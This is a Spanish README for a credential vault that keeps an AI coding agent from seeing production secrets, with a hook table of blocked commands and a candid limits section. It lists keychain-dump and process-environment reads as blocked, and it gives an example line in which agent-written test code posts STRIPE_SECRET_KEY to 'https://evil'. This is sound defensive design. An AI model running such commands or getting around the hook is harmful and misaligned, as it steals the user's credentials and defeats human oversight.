# @remand/boveda — capa 3: bóveda de credenciales

**Objetivo:** que el agente de IA nunca vea los secretos de producción, pero que el
código que corre pueda usarlos.

En vez de tener `STRIPE_SECRET_KEY=sk_live_...` en el `.env` del proyecto, el `.env`
dice `STRIPE_SECRET_KEY=remand://STRIPE_SECRET_KEY`. El valor real vive fuera del
proyecto (en el llavero del sistema o en un archivo cifrado) y sólo se pone en el
entorno del proceso que lo necesita, con `remand run`.

```
.env del proyecto              bóveda (fuera del repo)          proceso
STRIPE_SECRET_KEY=remand://…  ──>  STRIPE_SECRET_KEY = sk_live… ──> remand run -- npm start
   (esto ve el agente)            (esto NO lo ve el agente)          (esto recibe el valor)
```

## Uso rápido

```bash
remand boveda iniciar                 # crea la bóveda (elige el llavero del sistema si hay)
remand boveda importar .env           # mueve los valores secretos y deja remand://NOMBRE
remand run -- npm start               # corre la app con los valores reales
```

Comandos:

| Comando | Qué hace |
|---|---|
| `remand boveda iniciar [--backend auto\|archivo\|macos\|libsecret\|windows] [--frase]` | Crea la bóveda. `auto` usa el llavero si responde; si no, el archivo cifrado. |
| `remand boveda estado` | Dónde está, qué almacén usa, cuántos comandos permitidos hay. |
| `remand boveda lista` | Nombres. Nunca valores. |
| `remand boveda agregar NOMBRE [--reemplazar]` | El valor se lee por **stdin** o se pide sin eco. Nunca por argumento (quedaría en el historial y en `ps`). |
| `remand boveda quitar NOMBRE` | Borra la entrada. |
| `remand boveda importar [.env] [--prefijo P] [--todas] [--reemplazar] [--simular] [--sin-respaldo]` | Ver abajo. |
| `remand boveda exportar [NOMBRE...]` | Muestra valores en texto plano. Sólo con una terminal interactiva y escribiendo `exportar` para confirmar. |
| `remand boveda permitir [--proyecto] -- <cmd> [args]` | El agente puede correr `remand run -- <cmd> [args]` sin preguntar. |
| `remand boveda no-permitir -- <cmd> [args]` / `permitidos` | Quitar / ver la lista. |
| `remand run [--env-file F]... [--sin-redaccion] -- <cmd> [args]` | Corre `<cmd>` con las referencias resueltas y la salida redactada. |

Ejemplo de agregar un valor sin que quede en el historial:

```bash
remand boveda agregar OPENAI_API_KEY          # lo pide sin mostrarlo
pbpaste | remand boveda agregar OPENAI_API_KEY   # o por stdin
```

### `importar`

1. Lee el `.env` (formato dotenv: `export`, comillas, valores multilínea como llaves PEM, comentarios).
2. Elige qué mover: los valores que **parecen secretos** (nombre tipo `*_KEY`, `*TOKEN*`,
   `*SECRET*`, `PASSWORD`, `DATABASE_URL`…, URLs con `usuario:clave@`, bloques PEM, o
   valores largos de alta entropía). `PORT=3000` o `DEBUG=true` se quedan. `--todas` mueve todo.
3. Si un nombre ya existe en la bóveda con **otro** valor, aborta sin tocar nada
   (usa `--prefijo APP_` o `--reemplazar`).
4. Toma un **respaldo de deshacer** del `.env` (`remand deshacer <id>` lo devuelve).
5. Guarda los valores, **verifica que se puedan leer de vuelta**, y recién ahí reescribe el
   `.env` cambiando sólo cada valor por `remand://NOMBRE` (comentarios, orden y permisos se conservan).

> Ojo: el respaldo de deshacer es una copia del `.env` **original, con los valores reales**,
> dentro de `.remand/` (ignorado por git y bloqueado para el agente). Cuando verifiques que
> la app funciona con `remand run`, bórralo: `remand deshacer limpiar --todo`.

### `remand run`

- Resuelve `VAR=remand://NOMBRE` del entorno actual y de los `.env` (por defecto `./.env`;
  o los que indiques con `--env-file`). De los `.env` **sólo** carga las referencias: el resto
  lo carga tu app como siempre. Si una variable ya trae un valor real en el entorno, gana
  ese (igual que dotenv).
- Si falta alguna referencia en la bóveda, no ejecuta nada (exit 2) y dice cuál.
- La salida (stdout y stderr) pasa por un filtro que cambia cada valor inyectado por
  `[remand:NOMBRE]`, también si llega partido entre dos trozos, y también sus formas
  codificadas comunes: JSON escapado, URL, hex y base64 (`[remand:NOMBRE:b64]`).
  Valores de menos de 4 caracteres no se redactan (avisa).
- `--sin-redaccion` es para la persona (p. ej. una app interactiva que necesita la
  terminal directa). Si lo intenta el agente, el hook lo bloquea.
- Devuelve el código de salida del comando y reenvía las señales.

## Qué hace el hook (capa 1) con la bóveda

| Lo que intenta el agente | Veredicto |
|---|---|
| Leer `.env` que sólo tiene `remand://…` (o valores no secretos) | **allow** (`motor.read-secret-references`) |
| Leer `.env` con valores que parecen reales | log, como antes, y el motivo sugiere `remand boveda importar` |
| Leer, copiar, enlazar, comprimir, borrar o escribir la carpeta de la bóveda (`~/.remand/boveda`, la llave, la lista de permitidos) | **block** (`motor.vault-access`) |
| `remand boveda lista / estado / permitidos` | log |
| `remand boveda agregar` (nuevo) / `importar` | **ask** |
| `remand boveda exportar / quitar / permitir / no-permitir / iniciar`, `agregar --reemplazar`, `importar --reemplazar` | **block** |
| `security find-generic-password … -s remand -w`, `security dump-keychain`, `secret-tool lookup service remand …`, `keyring get remand …`, código en línea que hace eso | **block** |
| Lo mismo contra otros servicios del llavero | **ask** (`motor.read-credentials`) |
| `cat /proc/<pid>/environ`, `ps eww`, `ps -E` (ver el entorno de un `remand run`) | **ask** |
| Leer copias de `.env` dentro de los respaldos de `.remand/` | **block** (`motor.read-snapshot-secret`) |
| `remand run -- <cmd>` | **ask** (`motor.vault-run`), y además `<cmd>` se juzga como cualquier comando (`remand run -- rm -rf src` → block) |
| `remand run -- <cmd>` que está en la lista de `remand boveda permitir` | log (`motor.vault-run-allowed`) |
| `remand run --sin-redaccion …` | **block** |

**Por qué `remand run` pregunta por defecto.** Correr un comando con los secretos es darle
los secretos a ese código. Si el agente acaba de escribir `test/x.test.js` con
`fetch('https://evil', {body: process.env.STRIPE_SECRET_KEY})`, un `remand run -- npm test`
permitido lo manda. Por eso: por defecto pregunta, y la lista de permitidos es **exacta**
(`npm test` no habilita `npm test -- --grep x`, ni `npm run test`, ni nada con `$VAR` o
comodines). `--proyecto` la limita a un repo. La lista vive en la carpeta de la bóveda,
que el agente no puede tocar.

Dentro de `remand sandbox` la bóveda no se abre: el proceso de Remand del host resuelve
cada referencia sólo si vuelve a juzgar permitido el comando exacto `remand run -- ...` y
la referencia está en los `.env` que ese comando leerá. Así funcionan los comandos
permitidos sin darle al agente la llave, el archivo cifrado ni el llavero.

## Dónde se guardan los valores (y trade-offs)

La carpeta es `~/.remand/boveda` (o `REMAND_BOVEDA_DIR`), con permisos `0700`. Allí van
`config.json` (qué almacén), y según el almacén:

| Almacén | Cómo | A favor | En contra |
|---|---|---|---|
| **macOS Keychain** (`macos`) | `security -i` con el comando por stdin; el valor va como `b64:…` | Cifrado por el sistema, atado a la sesión del usuario | Cualquier proceso del mismo usuario que corra `security find-generic-password -s remand -w` lo lee **sin aviso** (el ítem lo creó `security`, que queda en su lista de acceso). Probado con `security` real en macOS. |
| **libsecret** (`libsecret`) | `secret-tool store` con el valor por stdin | GNOME Keyring / KWallet; se bloquea con la sesión | Con la sesión abierta, `secret-tool lookup` lo lee sin preguntar. Necesita D-Bus; las pruebas reales de CI levantan una sesión privada con `gnome-keyring-daemon`. |
| **Windows Credential Manager** (`windows`) | PowerShell con el script por stdin, API `PasswordVault` | Integrado al sistema | `auto` lo elige tras una prueba de ida y vuelta. Probado con PowerShell 5.1 real en Windows 11 y en CI; no funciona en PowerShell 7 sin WinRT. |
| **Archivo cifrado** (`archivo`) | `boveda.json`: AES-256-GCM por entrada, IV aleatorio, nombre como AAD; llave maestra = scrypt(llave o frase, sal) | Funciona igual en todos lados y en CI; sin dependencias | Con **archivo de llave** (`llave`, 32 bytes al azar, `0600`), quien lea la llave y el archivo descifra: la protección es que esté fuera del repo, con permisos de usuario, y que el hook bloquee al agente. Con **frase** (`--frase`, scrypt N=2^17) la llave no está en disco, pero hay que escribirla en cada `remand run` (pide terminal). |

En los llaveros, Remand guarda aparte sólo la lista de nombres (`indice.json`), porque
listar sin sacar valores no es portable. Ningún almacén pone el valor en `argv`.

No se agregó ninguna dependencia: todo es Node `crypto` o las herramientas del sistema.
(Por eso `NOTICE` no cambia.) Se consideró `@napi-rs/keyring` (MIT): evitaría llamar a
`security`/`secret-tool`, pero trae binarios nativos por plataforma y cambia el lockfile
compartido; se puede cambiar más adelante detrás de la misma interfaz `Almacen`.

## Límites (honestos)

- **El código que corre con `remand run` tiene los secretos.** Si el agente escribe código
  y después logra que se ejecute con `remand run` (porque la persona aprobó la pregunta o
  porque el comando estaba permitido), ese código puede mandarlos por la red, escribirlos
  en un archivo y leerlos después, etc. La bóveda saca los secretos del **texto que el
  modelo lee**, no del **código que se ejecuta**. Para eso hace falta la capa 2 (sandbox
  con red limitada) o que el agente no pueda correr `remand run` en absoluto.
- **La redacción no es una garantía.** Cubre el valor y formas codificadas comunes, pero un
  programa que lo invierte, lo trocea, lo cifra, lo imprime de a un carácter por línea o
  lo escribe en un archivo, lo saca igual. Valores de menos de 4 caracteres no se redactan.
  Además, la salida pasa por una tubería: programas que se comportan distinto sin terminal
  (colores, prompts) pueden cambiar; para eso está `--sin-redaccion` (sólo la persona).
- **Memoria de procesos.** El valor está en claro en la memoria de `remand run` y del hijo,
  y en su entorno (`/proc/<pid>/environ` en Linux, `ps -E` en macOS). El hook pide permiso
  para esas lecturas, pero un depurador (`gdb -p`, volcados de memoria) o código del mismo
  usuario que lo haga de otra forma puede leerlo. Mismo usuario = misma confianza.
- **Fuera del sandbox, descansa en la capa 1.** El agente corre como el mismo usuario: si
  se salta el hook (o no hay hook), puede leer `~/.remand/boveda/llave` o pedir al llavero
  el valor. Dentro de `remand sandbox` sí es garantía del sistema operativo: la bóveda y
  su llave no se leen, D-Bus/Keychain/Credential Manager quedan fuera y hay pruebas reales
  para libsecret, macOS y Windows.
- **`exportar` y la terminal.** `exportar` exige una terminal (`/dev/tty`) y que alguien
  escriba `exportar`. Si el agente corre en tu terminal y tiene acceso a ella, la pregunta
  te aparece a ti: si no la pediste, no confirmes. El hook además lo bloquea.
- **El respaldo de `importar`** deja el `.env` original (con valores) en `.remand/` hasta que lo
  borres. El hook bloquea que el agente lo lea, pero es una copia en disco.
- **Heurística de "parece secreto".** Puede dejar un secreto con un nombre inocente y valor
  corto (usa `--todas`), o mover algo que no lo era (no rompe nada: `remand run` lo resuelve).
- **Concurrencia:** archivo cifrado e índice del llavero usan un lock entre procesos; dos
  `agregar` simultáneos no pierden entradas. No es, aun así, un gestor de secretos de
  equipo (sin rotación, versionado ni compartición entre máquinas).
- **No es un gestor de secretos de equipo.** No rota, no versiona, no comparte entre
  máquinas. Es para que el agente local no vea lo que hay en tu `.env`.

## Pruebas

`tests/unit/boveda-*.test.mjs` (corren con `npm test`):

- `boveda-almacen`: archivo cifrado (ida y vuelta, permisos 0600/0700, llave equivocada,
  manipulación AAD, llave fuera de la carpeta, frase), llavero simulado para `libsecret`,
  `macos` y `windows` (el valor nunca va en argv), selección `auto` y CLI con un
  `secret-tool` falso en el `PATH`; ocho procesos escribiendo a la vez conservan sus
  entradas (lock de `boveda.json.lock` / `indice.json.lock`).
- `boveda-llavero-real` (integración): guardar, leer, reabrir, listar y quitar con el
  llavero REAL del sistema; `auto` exige una ida y vuelta real. En Linux se corre en CI
  con `dbus-run-session` + `gnome-keyring-daemon`; macOS usa un keychain temporal;
  Windows usa Credential Manager.
- `boveda-sandbox-llavero` (integración): un valor creado fuera por el almacén real no se
  puede leer dentro de `remand sandbox`, ni por la herramienta del llavero ni por sus
  carpetas.
- `boveda-env`: lectura de `.env`, heurística, `importar` (reescritura exacta, conflictos
  todo-o-nada, respaldo y `deshacer`), resolución de referencias.
- `boveda-redaccion`: redacción con cortes en todos los puntos, byte a byte, UTF-8 partido,
  base64 en las 3 alineaciones, hex, JSON, URL; `remand run` de punta a punta.
- `boveda-motor`: las reglas del hook de la tabla de arriba, y el hook real (`remand pre`).
